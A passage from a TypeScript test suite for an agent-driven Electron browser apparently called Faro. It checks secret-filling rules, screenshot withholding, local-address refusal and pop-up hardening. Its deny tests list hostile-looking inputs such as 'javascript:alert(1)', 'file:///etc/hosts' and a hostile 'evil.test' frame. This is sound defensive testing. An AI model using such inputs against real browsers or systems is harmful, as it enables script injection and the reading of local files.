 browser.takeControl('fixture','person');assert.equal((await pictures()).frames,1);
 // Given back with the card still there: withheld again.
 assert.equal(await browser.handBack('fixture','done',s.controlId,'live'),true);
 assert.deepEqual(await pictures(),{frames:0,stream:[['withheld','card_data']]});
 // The document is left: pictures come back.
 s.win.webContents.emit('did-navigate',{},'https://example.com/gracias');
 assert.equal(s.cardOnPage,false);assert.equal((await pictures()).frames,1);
});

// The checks Chromium's side makes before a secret is written: they run in the main process, where a hostile frame cannot rewrite them.
test('a secret from the Cofre is never written into another site\'s frame, a plain-http page or frame, or a page that changed site', async () => {
 const refused=async(setup: any,fillKind: any,message: any)=>{
  const f=await fillable();setup(f);
  const answer=await f.fill(fillKind);
  assert.match(String(answer.error),message);assert.equal(answer.result,undefined);assert.equal(f.writes.length,0,'nothing was written');
 };
 const frameOf=(f: any,origin: any,url=origin+'/')=>{f.browser.target=()=>({frame:{url,origin,parent:null},ref:'e1'})};
 // The field belongs to another site's frame (an ad, a hostile embed): login and card alike.
 await refused((f: any)=>frameOf(f,'https://evil.test'),'login',/otro sitio/);
 await refused((f: any)=>frameOf(f,'https://evil.test'),'card',/otro sitio/);
 // A login is for the site she approved, not a subdomain of it; a card's own site may use one.
 await refused((f: any)=>frameOf(f,'https://pay.example.com'),'login',/otro sitio/);
 // A frame that does not use https, even on her site.
 await refused((f: any)=>frameOf(f,'http://example.com'),'login',/https/);
 // The page's address is plain http.
 await refused((f: any)=>{f.session.win.webContents.url='http://example.com/'},'login',/https/);
 // The page left her site between her approval and the write.
 await refused((f: any)=>{f.session.win.webContents.url='https://evil.test/'},'login',/sitio cambi/);
 await refused((f: any)=>{f.session.win.webContents.url='https://evil.test/'},'card',/sitio cambi/);
 // A card into a known payment provider's frame on her site, or into her site's own subdomain, goes through.
 for(const origin of ['https://js.stripe.com','https://checkout.example.com']){
  const f=await fillable();f.browser.target=()=>({frame:{url:origin+'/',origin,parent:null},ref:'e1'});
  assert.deepEqual((await f.fill('card')).result,{ok:true},origin);assert.equal(f.writes.length,1);
 }
 // But a login is never written into a payment provider's frame.
 await refused((f: any)=>frameOf(f,'https://js.stripe.com'),'login',/otro sitio/);
});

// ── A page Faro itself refused ──

const BLOCKED=[-20,'ERR_BLOCKED_BY_CLIENT'];

test('a page Faro refused is one line in place of a white picture; a page the site failed is not', async () => {
 const {browser,session:s,pictures}=await fillable();
 const refusals: Record<string, string>={};Object.assign(context,{refusedLately:(host: any)=>refusals[host]});
 const wc=s.win.webContents;
 // As Electron leaves it (measured in test/browser/harness.ts): a refused load commits an empty error document, the
 // window's address reads as the refused one, 'did-fail-load' fires and 'did-navigate' does not.
 const fails=(url: any,[errno,desc]=BLOCKED,main=true)=>{if(main)wc.url=url;wc.emit('did-fail-load',{},errno,desc,url,main)};
 assert.equal((await pictures()).frames,1,'an ordinary page is seen');
 // The site failed, a frame inside the page was refused, a name does not exist: none of that is Faro refusing the page.
 fails('https://example.org/',[-102,'ERR_CONNECTION_REFUSED']);
 fails('http://127.0.0.1:5006/',BLOCKED,false);
 refusals['no-existe.example']='unresolved';fails('https://no-existe.example/');
 assert.equal(s.refusedPage,false);assert.equal((await pictures()).frames,1);
 // One of Faro's own services on this Mac asked for by another site's page, cancelled by Faro's own rule before it
 // left: no white picture, the state and its one code.
 fails('http://127.0.0.1:5006/');
 assert.equal(s.refusedPage,true);
 assert.deepEqual(await pictures(),{frames:0,stream:[['withheld','private_page']]});
 // What the agent is told for that page: that it is this Mac's, in the one sentence there is for it.
 assert.match(browser.loadError({code:'ERR_BLOCKED_BY_CLIENT',url:'http://127.0.0.1:5006/'}),/No abro 127\.0\.0\.1: es una dirección de este Mac o de la red local/);
 // Proton's sign-in is a page like any other now: nothing in the browser's rules names it, and a failure there is the site's.
 assert.equal(/protonSurface|passPrivateSite/.test(source),false);
 fails('https://account.proton.me/login',[-102,'ERR_CONNECTION_REFUSED']);assert.equal(s.refusedPage,false);
 // The window opens a page it may open: pictures come back.
 wc.url='https://account.proton.me/login';wc.emit('did-navigate',{},wc.url);
 assert.equal(s.refusedPage,false);assert.equal((await pictures()).frames,1);
 // An address inside her Mac or its network is refused by Faro too (by the proxy: Chromium only sees a failed tunnel).
 refusals['192.168.1.1']='inside';fails('https://192.168.1.1/',[-111,'ERR_TUNNEL_CONNECTION_FAILED']);
 assert.deepEqual(await pictures(),{frames:0,stream:[['withheld','private_page']]});
 // The next failure is the site's own: that blank page is not called private.
 fails('https://example.org/',[-102,'ERR_CONNECTION_REFUSED']);
 assert.equal(s.refusedPage,false);assert.equal((await pictures()).frames,1);
 // Her card on a page wins: that line is the one that matters there.
 fails('http://192.168.1.1/',[-111,'ERR_TUNNEL_CONNECTION_FAILED']);s.cardOnPage=true;
 assert.deepEqual(await pictures(),{frames:0,stream:[['withheld','card_data']]});s.cardOnPage=false;
 // A window she holds is hers to see as it is.
 browser.takeControl('fixture','person');assert.equal((await pictures()).frames,1);
});

test('a picture being taken while her card is filled is dropped, never sent', async () => {
 const {browser,session:s,socket,fill}=await fillable();
 let release: any;s.win.webContents.capture=()=>new Promise(r=>release=r);
 socket.sent= [] as any[];const pending=browser.sendFrame('fixture',s);
 s.watched=false;assert.deepEqual((await fill('card')).result,{ok:true});s.watched=true;
 release(img(1280,900));await pending;
 assert.equal(socket.sent.some((m: any)=>m.type==='frame'),false);
 assert.deepEqual(socket.sent.filter((m: any)=>m.type==='stream').map((m: any)=>m.state),['withheld']);
});

test('she takes the window while the pointer of a Cofre fill is being shown: the secret is not written into a page she holds', async () => {
 const {browser,session:s,socket,writes}=await fillable();
 // The picture that shows the pointer is slow; she takes the window meanwhile.
 let release: any;s.win.webContents.capture=()=>new Promise(r=>release=r);
 const id=randomUUID();
 const filling=socket.receive({id,op:'fill',params:{sessionKey:'fixture',ref:'e1',value:'4242424242424242',expectedDomain:'example.com',kind:'card'}});
 for(let i=0;i<20&&!release;i++)await new Promise(r=>setImmediate(r));
 assert.equal(typeof release,'function','the fill waits on the live picture');
 browser.takeControl('fixture','person');release(img(1280,900));await filling;
 assert.match(socket.sent.find((m: any)=>m.id===id).error,/agentBrowser\.personControls/);
 assert.equal(writes.length,0);assert.equal(s.cardOnPage,false);assert.equal(s.secretOnPage,false);
});

test('giving a window back stops screenshots only if she wrote in it or the agent had handed it over', async () => {
 const typed=async(events: any)=>{const f=await fillable(),{browser,session:s}=f;s.drive=true;browser.takeControl('fixture','person');await browser.sendFrame('fixture',s);if(events){browser.input('fixture',events,scope(s));await s.inputs}return f};
 // She only looked, clicked and scrolled.
 let f=await typed([{t:'tap',x:.5,y:.5},{t:'wheel',x:.5,y:.5,dx:0,dy:40},{t:'key',key:'Enter'}]);
 assert.equal(await f.browser.handBack('fixture','done',f.session.controlId,'live'),true);assert.equal(f.session.secretOnPage,false);
 // She wrote something (a code, a username): it may still be on the page.
 f=await typed([{t:'text',text:'482913'}]);
 assert.equal(await f.browser.handBack('fixture','done',f.session.controlId,'live'),true);assert.equal(f.session.secretOnPage,true);
 // She typed with no field in focus (keys at the page itself): nothing of hers was written anywhere.
 f=await fillable();f.session.win.webContents.takesText=false;f.session.drive=true;f.browser.takeControl('fixture','person');await f.browser.sendFrame('fixture',f.session);
 f.browser.input('fixture',[{t:'text',text:'  '}],{viewId:f.session.liveView.id,controlId:f.session.controlId});await new Promise(r=>setTimeout(r,60));
 assert.equal(await f.browser.handBack('fixture','done',f.session.controlId,'live'),true);assert.equal(f.session.secretOnPage,false);
 // What she wrote was on a page that is gone by the time she gives the window back.
 f=await typed([{t:'text',text:'482913'}]);f.session.win.webContents.emit('did-navigate',{},'https://example.com/dentro');
 assert.equal(await f.browser.handBack('fixture','done',f.session.controlId,'live'),true);assert.equal(f.session.secretOnPage,false);
 // A hold from an earlier take does not count for the next one.
 f=await typed([{t:'text',text:'x'}]);await f.browser.handBack('fixture','done',f.session.controlId,'live');f.session.secretOnPage=false;
 f.browser.takeControl('fixture','person');assert.equal(await f.browser.handBack('fixture','done',f.session.controlId,'live'),true);assert.equal(f.session.secretOnPage,false);
 // The agent handed it over for her to sign in or enter something: always.
 f=await fillable();f.browser.takeControl('fixture','handoff');
 assert.equal(await f.browser.handBack('fixture','done',f.session.controlId,'live'),true);assert.equal(f.session.secretOnPage,true);
});

// ── Pop-ups: a page's «sign in with…» window ──

/** The window Chromium makes when a page's `window.open` was allowed, as it reaches `did-create-window`. */
function childOf(main: any,{opener=true}={}){const child=new Window();child.webContents.opener=opener?{}:null;child.webContents.getLastWebPreferences=()=>({sandbox:true,contextIsolation:true,nodeIntegration:false});child.webContents.url='https://accounts.example/login';child.webContents.capture=async()=>img(...child.getContentSize() as [number, number]);child.webContents.navigationHistory={canGoBack:()=>false,goBack(){}};return child}
const plain=(value: any)=>JSON.parse(JSON.stringify(value));
const asks=(win: any,url: any)=>win.webContents.openHandler({url,features:'',frameName:'',disposition:'new-window'});
const opens=(main: any,child: any,url='https://accounts.example/login')=>{const answer=asks(main,url);if(answer.action==='allow')main.webContents.emit('did-create-window',child,{url});return answer};

test('a pop-up that keeps its opener is a hidden window of its own in front of the conversation; the page that opened it waits under it with what was known of it, and is back when it closes', async () => {
 const {browser,session:s,socket}=await live(),main=s.win;
 s.secretOnPage=true;s.cardOnPage=true;const version=s.documentVersion??0;
 const child=childOf(main),shown=[...watchWindow(main)],shownChild=watchWindow(child);
 const answer=opens(main,child);
 // Asked of Chromium itself (so `window.opener` is real), hidden, with this profile's own hardening given again in full.
 assert.equal(answer.action,'allow');assert.equal(answer.outlivesOpener,true);
 assert.equal(answer.overrideBrowserWindowOptions.show,false);
 assert.deepEqual({...answer.overrideBrowserWindowOptions.webPreferences},{sandbox:true,contextIsolation:true,nodeIntegration:false,nodeIntegrationInSubFrames:true,backgroundThrottling:false,webSecurity:true,disableDialogs:true});
 assert.deepEqual([answer.overrideBrowserWindowOptions.width,answer.overrideBrowserWindowOptions.height,answer.overrideBrowserWindowOptions.useContentSize],[...main.getContentSize(),true]);
 // In front: the conversation's page is the pop-up; what was known of the opener's document is kept for it, not carried over.
 assert.equal(s.win,child);assert.equal(s.opener.win,main);assert.equal(s.opener.host,'example.com');
 assert.deepEqual([s.secretOnPage,s.cardOnPage,s.opener.secretOnPage,s.opener.cardOnPage],[false,false,true,true]);
 assert.equal(child.webContents.throttled,false);assert.equal(s.documentVersion,version+1);assert.equal(s.liveView,undefined);
 assert.deepEqual([...shown,...shownChild],[]);assert.equal(child.isVisible(),false);assert.equal(child.isFocused(),false);
 // Its picture says whose pop-up it is; her input, drawn on that picture, reaches the pop-up and nothing else.
 socket.sent= [] as any[];await browser.sendFrame('fixture',s);
 const frame=socket.sent.find((m: any)=>m.type==='frame');assert.equal(frame.url,'https://accounts.example/login');assert.deepEqual(plain(frame.popup),{opener:'example.com'});
 browser.input('fixture',[{t:'tap',x:.5,y:.5}],scope(s));await s.inputs;
 assert.ok(child.webContents.events.some((e: any)=>e.type==='mouseDown'));assert.equal(main.webContents.events.length,0);
 // The page under it moves on by itself: its own state follows, the conversation's (the pop-up's) does not.
 s.secretOnPage=true;const front=s.documentVersion;main.webContents.url='https://example.com/next';main.webContents.emit('did-navigate',{},main.webContents.url);
 assert.deepEqual([s.opener.secretOnPage,s.opener.cardOnPage,s.secretOnPage,s.documentVersion],[false,false,true,front]);
 // The pop-up closes itself (nobody refuses that): she is back on the opener without doing anything, still holding it.
 socket.sent= [] as any[];child.close();
 assert.equal(child.isDestroyed(),true);assert.equal(s.win,main);assert.equal(s.opener,undefined);assert.equal(main.isDestroyed(),false);
 assert.deepEqual([s.secretOnPage,s.cardOnPage,s.control,s.unread,s.popupNews],[false,false,'person','closed','closed']);
 assert.equal(socket.sent.some((m: any)=>m.type==='control'),false);assert.equal(s.documentVersion,front+1);
 await browser.sendFrame('fixture',s);const back=socket.sent.find((m: any)=>m.type==='frame');assert.equal(back.url,'https://example.com/next');assert.equal(back.popup,undefined);
 assert.deepEqual(shown,[]);
});

test('the agent reads before it acts when another window came in front, and its reading says what happened, once', async () => {
 const {browser,session:s,socket}=await fresh(),main=s.win;browser.settle=async()=>{};
 const child=childOf(main);opens(main,child);
 const run=async(op: any,params={})=>{const id=randomUUID();await socket.receive({id,op,params:{sessionKey:'fixture',...params}});return socket.sent.find((m: any)=>m.id===id)};
 for(const [op,params] of [['key',{key:'Enter'}],['click',{ref:'e1'}],['describe',{ref:'e1'}],['scroll',{}],['back',{}],['focused',{}],['find',{text:'x'}]]) assert.equal((await run(op,params)).error,'agentBrowser.popupOpened',op);
 // A look is not an action: where it is can be asked, and it is the pop-up.
 assert.equal((await run('location')).result.url,'https://accounts.example/login');
 // The reading frees its hands and names the opener (readings carry it: outside(), snapshot).
 assert.deepEqual(plain(browser.popupSaid(s)),{popup:{opener:'example.com'}});assert.equal(s.unread,undefined);
 // «Atrás» with nowhere to go back to inside the pop-up closes it; then the opener must be read again.
 assert.equal((await run('back')).result.url,'https://example.com/');
 assert.equal(child.isDestroyed(),true);assert.equal(s.win,main);
 assert.equal((await run('key',{key:'Enter'})).error,'agentBrowser.popupClosed');
 assert.deepEqual(plain(browser.popupSaid(s)),{popupClosed:true});assert.deepEqual(plain(browser.popupSaid(s)),{});
 // While she holds the window the step says that, not this.
 opens(main,childOf(main));browser.takeControl('fixture','person');
 assert.match((await run('key',{key:'Enter'})).error,/Tu persona tiene el control/);
});

test('a new tab or a window without opener is not a pop-up: the window that asked goes there, and the one made for it never loads', async () => {
 const {session:s}=await fresh(),main=s.win;
 const tab=childOf(main,{opener:false});opens(main,tab,'https://example.com/terms');
 assert.equal(tab.isDestroyed(),true);assert.equal(context.stillborn.has(tab.webContents.id),true);
 assert.equal(s.win,main);assert.equal(s.opener,undefined);assert.equal(s.unread,undefined);assert.equal(main.webContents.url,'https://example.com/terms');
 // Nothing that is not a web page, with or without opener.
 for(const url of ['javascript:alert(1)','file:///etc/hosts','data:text/html,x','blob:https://example.com/1','chrome://settings']){assert.equal(asks(main,url).action,'deny',url);assert.equal(main.webContents.url,'https://example.com/terms')}
 const empty=childOf(main,{opener:false});opens(main,empty,'about:blank');assert.equal(empty.isDestroyed(),true);assert.equal(main.webContents.url,'https://example.com/terms');
 // A window that did not come out in this profile, sandboxed and isolated, is not kept either.
 for(const prefs of [{sandbox:false,contextIsolation:true,nodeIntegration:false},{sandbox:true,contextIsolation:true,nodeIntegration:true}]){const weak=childOf(main);weak.webContents.getLastWebPreferences=()=>prefs;opens(main,weak);assert.equal(weak.isDestroyed(),true);assert.equal(s.win,main)}
 const foreign=childOf(main);foreign.webContents.session={};opens(main,foreign);assert.equal(foreign.isDestroyed(),true);assert.equal(s.win,main);
 // …nor one whose preferences cannot be read at all: what is not known to be hardened is not kept.
 s.popups= [] as any[];
 for(const unreadable of [undefined,()=>null,()=>undefined]){const unknown=childOf(main);unknown.webContents.getLastWebPreferences=unreadable;opens(main,unknown);assert.equal(unknown.isDestroyed(),true);assert.equal(s.win,main);assert.equal(s.opener,undefined)}
});

test('a form posted into a new tab goes to the window that asked as a POST with its fields and referrer, never as a bare GET', async () => {
 const {session:s}=await fresh(),main=s.win,loads= [] as any[];
 main.webContents.loadURL=(url: any,options: any)=>{loads.push({url,options});main.webContents.url=url;return Promise.resolve()};
 const body={contentType:'application/x-www-form-urlencoded',data:[{type:'rawData',bytes:Buffer.from('token=abc&importe=12')}]};
 const referrer={url:'https://shop.example/checkout',policy:'strict-origin-when-cross-origin'};
 // target="_blank": Chromium makes a window without opener; it is thrown away and the page that asked goes there.
 const tab=childOf(main,{opener:false});
 const details={url:'https://pay.example/pay',features:'',frameName:'',disposition:'foreground-tab',postBody:body,referrer};
 assert.equal(main.webContents.openHandler(details).action,'allow');main.webContents.emit('did-create-window',tab,details);
 assert.equal(tab.isDestroyed(),true);assert.equal(s.win,main);
 assert.equal(loads.length,1);assert.equal(loads[0].url,'https://pay.example/pay');
 assert.equal(loads[0].options.postData,body.data);assert.equal(loads[0].options.extraHeaders,'Content-Type: application/x-www-form-urlencoded');
 assert.equal(loads[0].options.httpReferrer,referrer);
 // A multipart form keeps its boundary; the same holds where no window is made at all (a ⌘-click).
 const multipart={contentType:'multipart/form-data',boundary:'----faro',data:[{type:'rawData',bytes:Buffer.from('x')}]};
 assert.equal(main.webContents.openHandler({url:'https://pay.example/upload',features:'',frameName:'',disposition:'background-tab',postBody:multipart,referrer}).action,'deny');
 assert.equal(loads[1].options.extraHeaders,'Content-Type: multipart/form-data; boundary=----faro');assert.equal(loads[1].options.postData,multipart.data);
 // A plain link still loads as a GET, with who sent it.
 const link=childOf(main,{opener:false});const plainDetails={url:'https://example.com/terms',features:'',frameName:'',disposition:'foreground-tab',referrer};
 main.webContents.openHandler(plainDetails);main.webContents.emit('did-create-window',link,plainDetails);
 assert.equal(loads[2].options.postData,undefined);assert.equal(loads[2].options.extraHeaders,undefined);assert.equal(loads[2].options.httpReferrer,referrer);
});

test('a request that says it keeps no opener makes no window at all; every window Chromium is let make counts, kept or not; a loop gets neither windows nor loads without end', async () => {
 const {session:s}=await fresh(),main=s.win;let made=0,loads=0;
 main.webContents.on('did-create-window',()=>made++);const load=main.webContents.loadURL.bind(main.webContents);main.webContents.loadURL=(url: any)=>{loads++;return load(url)};
 const request=(url: any,features: any,disposition='foreground-tab',frameName='')=>main.webContents.openHandler({url,features,frameName,disposition});
 // `noopener`, `noreferrer`, a ⌘-click: denied (Chromium makes nothing) and the window that asked goes there, as before pop-ups existed.
 for(const [features,disposition] of [['noopener','foreground-tab'],['noreferrer','foreground-tab'],['width=300,noopener','new-window'],['','background-tab']]){
  const url=`https://example.com/tab?${encodeURIComponent(features+disposition)}`;
  assert.equal(request(url,features,disposition).action,'deny');assert.equal(main.webContents.url,url);
 }
 assert.deepEqual([made,loads,s.popups.length,s.newTabs.length,s.opener],[0,4,0,4,undefined]);
 // In a tight loop: no window, and only the minute's allowance of loads; then nothing.
 for(let i=0;i<300;i++)assert.equal(request(`https://example.com/loop?i=${i}`,'noopener').action,'deny');
 assert.deepEqual([made,loads,s.newTabs.length],[0,context.NEW_TABS_A_MINUTE,context.NEW_TABS_A_MINUTE]);
 assert.match(main.webContents.url,new RegExp(`i=${context.NEW_TABS_A_MINUTE-5}$`));
 // A window allowed and then thrown away (a plain link: no opener, known only once it exists) counts like one kept.
 s.newTabs= [] as any[];loads=0;
 for(let i=0;i<context.POPUPS_A_MINUTE;i++){const tab=childOf(main,{opener:false});assert.equal(opens(main,tab,`https://example.com/link?i=${i}`).action,'allow');assert.equal(tab.isDestroyed(),true)}
 assert.deepEqual([made,s.popups.length,loads],[context.POPUPS_A_MINUTE,context.POPUPS_A_MINUTE,context.POPUPS_A_MINUTE]);
 // Past it Chromium is let make no more. A plain link still goes where it points; a window someone asked for by name or with features gets nothing.
 assert.equal(request('https://example.com/link?i=9','').action,'deny');assert.equal(main.webContents.url,'https://example.com/link?i=9');
 assert.equal(request('https://accounts.example/login','width=480,height=640','new-window','login').action,'deny');assert.equal(main.webContents.url,'https://example.com/link?i=9');
 assert.deepEqual([made,s.popups.length],[context.POPUPS_A_MINUTE,context.POPUPS_A_MINUTE]);
 // The minute passes: a sign-in pop-up opens again.
 s.popups=s.popups.map((at: any)=>at-61_000);const child=childOf(main);
 assert.equal(main.webContents.openHandler({url:'https://accounts.example/login',features:'width=480,height=640',frameName:'login',disposition:'new-window'}).action,'allow');
 main.webContents.emit('did-create-window',child,{url:'https://accounts.example/login'});assert.equal(s.win,child);
});

test('no window of the agents’ browser is heard: the one the agent opens and a pop-up are muted as they are wired', async () => {
 const {session:s}=await fresh(),main=s.win;assert.equal(main.webContents.muted,true);
 const child=childOf(main);opens(main,child);assert.equal(s.win,child);assert.equal(child.webContents.muted,true);
 // A window that is not kept is destroyed before it loads anything: it never had a page to hear.
 const tab=childOf(main,{opener:false});opens(s.opener.win,tab,'https://example.com/terms');assert.equal(tab.isDestroyed(),true);
});

test('one pop-up at a time and one deep; a page cannot open them without end', async () => {
 const {session:s}=await fresh(),main=s.win;
 const first=childOf(main);opens(main,first);
 // What the pop-up itself opens loads inside it; an empty window from it is nothing.
 assert.equal(asks(first,'https://accounts.example/help').action,'deny');assert.equal(first.webContents.url,'https://accounts.example/help');
 assert.equal(asks(first,'about:blank').action,'deny');assert.equal(s.win,first);
 // A second one from the same page takes the first one's place.
 const second=childOf(main);opens(main,second);
 assert.equal(first.isDestroyed(),true);assert.equal(s.win,second);assert.equal(s.opener.win,main);assert.deepEqual([s.unread,s.popupNews],['opened',undefined]);
 // The minute's allowance: counted when one really opens, refused past it.
 for(let i=0;i<context.POPUPS_A_MINUTE-2;i++)assert.equal(opens(main,childOf(main)).action,'allow');
 assert.equal(asks(main,'https://accounts.example/again').action,'deny');
 // During a human verification nothing new comes in front and the window is not sent elsewhere: the challenge stays where it is.
 s.popups= [] as any[];s.win.close();s.challenge={id:'c',w:1280,h:900};const was=main.webContents.url;
 assert.equal(asks(main,'https://example.com/help').action,'deny');assert.equal(main.webContents.url,was);assert.equal(s.win,main);
 // Under a collaboration's lease the agent's page opens nothing outside it, pop-up or not; while she drives, it may.
 Object.assign(context,require('../../shared/collaboration-browser.ts'));
 s.challenge=undefined;s.collaboration={requestId:'col_1',origin:'https://example.com',expiresAt:Date.now()+30_000};
 assert.equal(asks(main,'https://accounts.example/login').action,'deny');assert.equal(main.webContents.url,was);
 assert.equal(asks(main,'about:blank').action,'deny');
 assert.equal(asks(main,'https://example.com/login').action,'allow');
 s.control='person';assert.equal(asks(main,'https://accounts.example/login').action,'allow');
});

test('a pop-up sent to an address Faro refuses is closed, and the page that opened it says so under its picture until the next thing happens', async () => {
 const {browser,session:s,socket}=await live(),main=s.win;
 Object.assign(context,{refusedLately:(host: any)=>host==='192.168.1.1'?'inside':undefined});
 const child=childOf(main);opens(main,child);
 // The provider's own failure is not Faro's: the pop-up stays.
 child.webContents.emit('did-fail-load',{},-102,'ERR_CONNECTION_REFUSED','https://accounts.example/login',true);assert.equal(s.win,child);
 child.webContents.url='https://192.168.1.1/';child.webContents.emit('did-fail-load',{},-111,'ERR_TUNNEL_CONNECTION_FAILED','https://192.168.1.1/',true);
 assert.equal(child.isDestroyed(),true);assert.equal(s.win,main);assert.deepEqual([s.popupNews,s.popupRefused,s.refusedPage],['refused',true,false]);
 socket.sent= [] as any[];await browser.sendFrame('fixture',s);
 const frame=socket.sent.find((m: any)=>m.type==='frame');assert.deepEqual(plain(frame.popup),{refused:true});assert.ok(!JSON.stringify(socket.sent).includes('192.168'));
 assert.deepEqual(plain(browser.popupSaid(s)),{popupRefused:true});
 // Her next tap on the page takes the line away.
 browser.input('fixture',[{t:'tap',x:.5,y:.5}],scope(s));await s.inputs;assert.equal(s.popupRefused,undefined);
});

test('a pop-up goes with its conversation: the idle sweep, a page that is destroyed, Faro quitting; what is remembered is the page that opened it', async () => {
 for(const end of [(b: any,s: any)=>{s.lastUsed=0;b.reap()},(b: any,s: any)=>s.opener.win.destroy(),(b: any)=>b.stop()]){
  const {browser,session:s}=await fresh(),main=s.win;const child=childOf(main);opens(main,child);
  end(browser,s);
  assert.equal(main.isDestroyed(),true);assert.equal(child.isDestroyed(),true);
 }
 const {browser,session:s}=await fresh(),main=s.win;opens(main,childOf(main));
 s.lastUsed=0;browser.reap();
 assert.equal(browser.sessions.has('fixture'),false);assert.equal(browser.closed.get('fixture').url,'https://example.com/');
});

// ── What the Cofre wrote is Faro's to know, not the page's to say ──

test('the secret the Cofre wrote is kept for its document: taken out of whatever the agent is given of the page, and the page is pictured again only once no frame says it, asked apart from the page', async () => {
 const {browser,session:s,socket,fill}=await fillable(),wc=s.win.webContents;
 const op=async(name: any,params={})=>{const id=randomUUID();await socket.receive({id,op:name,params:{sessionKey:'fixture',...params}});return socket.sent.find((m: any)=>m.id===id)};
 // A user name is no secret (the server says which is); a password is kept, in memory, for this document.
 const id=randomUUID();await socket.receive({id,op:'fill',params:{sessionKey:'fixture',ref:'e1',value:'lupe',expectedDomain:'example.com',kind:'login',secret:false}});
 assert.deepEqual([s.secretOnPage,...s.cofre],[true]);
 assert.deepEqual((await fill('login','S3creta!x')).result,{ok:true});
 assert.deepEqual([...s.cofre],['S3creta!x']);
 // The page says it somewhere a reading quotes (its title here; a field that lost its tag, its text): the agent's answer has not got it.
 wc.title='Hola S3creta!x';wc.url='https://example.com/#/S3creta!x';
 const where=(await op('location')).result;
 assert.deepEqual([where.title,where.url],['Hola agentBrowser.cofreValue','https://example.com/#/agentBrowser.cofreValue']);
 wc.url='https://example.com/';
 // Nor does a step's failure that quotes the page.
 const dispatch=browser.dispatch;browser.dispatch=async()=>{throw new Error('lo tapa button «S3creta!x»')};
 assert.equal((await op('click',{ref:'e1'})).error,'lo tapa button «agentBrowser.cofreValue»');browser.dispatch=dispatch;
 // Faro's own look at the page (the total before a payment) is not the model's reading: it is the page as it is.
 browser.dispatch=async()=>({url:'https://example.com/',text:'Has escrito S3creta!x'});
 assert.equal((await op('text')).result.text,'Has escrito S3creta!x');browser.dispatch=dispatch;
 // The page moves on by `#/…`. What decides is whether a frame still says the value, asked in a world of its own:
 // some frame does, or one cannot be asked → no picture; none does → pictured again, and nothing is kept.
 const asked= [] as any[];let says: boolean[] | undefined=[true];browser.inOwnWorld=async(_wc: any,script: any)=>{asked.push(script);return says};
 assert.match((await op('screenshot')).error,/No hago capturas/,'the same document, not moved: nothing is asked');assert.equal(asked.length,0);
 wc.emit('did-navigate-in-page',{},'https://example.com/#/dentro',true);
 assert.match((await op('screenshot')).error,/No hago capturas/);assert.equal(asked.length,1);
 says=undefined;assert.match((await op('screenshot')).error,/No hago capturas/);
 says=[false,true];assert.match((await op('screenshot')).error,/No hago capturas/);
 assert.deepEqual([s.secretOnPage,...s.cofre],[true,'S3creta!x']);
 says=[false,false];assert.equal((await op('screenshot')).result.mime,'image/jpeg');
 assert.deepEqual([s.secretOnPage,...s.cofre],[false]);
 // Another site's document takes what was kept with it.
 await fill('login','S3creta!x');wc.emit('did-navigate',{},'https://example.com/otra');wc.emit('did-navigate',{},'https://otro.example/');
 assert.deepEqual([s.secretOnPage,...s.cofre],[false]);
});

test('a new document of the same site can show again what the Cofre wrote (back to the form, a form sent back filled in): it is not pictured until no frame says it', async () => {
 const {browser,session:s,socket,fill}=await fillable(),wc=s.win.webContents;
 const shot=async()=>{const id=randomUUID();await socket.receive({id,op:'screenshot',params:{sessionKey:'fixture'}});return socket.sent.find((m: any)=>m.id===id)};
 let says: boolean[] | undefined=[false];browser.inOwnWorld=async()=>says;
 const go=(url: any)=>{wc.url=url;wc.emit('did-navigate',{},url)};
 go('https://example.com/pago');
 assert.deepEqual((await fill('card','4111111111111111')).result,{ok:true});
 // The next step of the checkout says nothing of it: asked, pictured, and that document keeps nothing.
 go('https://www.example.com/revisar');
 assert.deepEqual([s.secretOnPage,...s.cofre],[true,'4111111111111111']);
 assert.equal((await shot()).result.mime,'image/jpeg');assert.deepEqual([s.secretOnPage,...s.cofre],[false]);
 // «Atrás»: Chromium puts the number back in its field. Not pictured while a frame says it, or while it cannot be asked.
 go('https://example.com/pago');says=[true];
 assert.match((await shot()).error,/No hago capturas/);
 says=undefined;assert.match((await shot()).error,/No hago capturas/);
 says=[false];assert.equal((await shot()).result.mime,'image/jpeg');
 // Another site's page has nothing of it; back on the shop it is looked for again.
 go('https://otro.example/');assert.deepEqual([s.secretOnPage,...s.cofre],[false]);
 go('https://example.com/pago');says=[true];assert.match((await shot()).error,/No hago capturas/);
 // Long after it was written, a new document starts with nothing, and nothing is kept.
 s.cofreRecent.at-=context.AgentBrowser.COFRE_CARRY_MS+1;
 go('https://example.com/otra');assert.deepEqual([s.secretOnPage,...s.cofre,s.cofreRecent],[false,undefined]);
});

test('what she wrote with her own hands is not known: its mark does not go with a change of route, only with another document', async () => {
 const {browser,session:s,socket}=await fillable(),wc=s.win.webContents;
 const shot=async()=>{const id=randomUUID();await socket.receive({id,op:'screenshot',params:{sessionKey:'fixture'}});return socket.sent.find((m: any)=>m.id===id)};
 browser.inOwnWorld=async()=>[false];
 // The agent handed her the window to sign in, and it comes back.
 browser.takeControl('fixture','handoff');assert.equal(await browser.handBack('fixture','released'),true);
 assert.deepEqual([s.secretOnPage,s.byHand],[true,true]);
 wc.emit('did-navigate-in-page',{},'https://example.com/#/cuenta',true);
 assert.match((await shot()).error,/No hago capturas/);
 wc.emit('did-navigate',{},'https://example.com/cuenta');
 assert.deepEqual([s.secretOnPage,s.byHand],[false,false]);assert.equal((await shot()).result.mime,'image/jpeg');
});

test('a password manager\'s page is never pictured for the agent and has no x/y to press; her own view of it is what it was', async () => {
 const {session:s,socket,pictures}=await fillable(),wc=s.win.webContents;
 const op=async(name: any,params={})=>{const id=randomUUID();await socket.receive({id,op:name,params:{sessionKey:'fixture',...params}});return socket.sent.find((m: any)=>m.id===id)};
 assert.equal((await op('screenshot')).result.mime,'image/jpeg','any other page is pictured');
 wc.url='https://pass.proton.me/u/0/share/x/item/y';
 assert.equal((await op('screenshot')).error,'agentBrowser.vaultPicture');
 for(const point of ['describeAt','clickAt'])assert.equal((await op(point,{x:10,y:10})).error,'agentBrowser.vaultPoint');
 const hers=await pictures();
 assert.equal(hers.frames,1,'she sees it as ever');assert.ok(!hers.stream.some(([state]: any)=>state==='withheld'));
 // A host that only looks like one is a page like any other.
 wc.url='https://pass.proton.me.ejemplo.com/';assert.equal((await op('screenshot')).result.mime,'image/jpeg');
});

test('on a password manager, what a step of the agent\'s makes the page copy does not stay on the clipboard: what it held comes back, and the agent is told', async () => {
 const {browser,session:s}=await fresh(),wc=s.win.webContents;
 const hers={'text/plain':'lo suyo','text/html':'<b>lo suyo</b>','electron application/osclipboard;format="de una app"':'x'};
 // The step, as the page answers it: a click on «copy» puts the password on the clipboard.
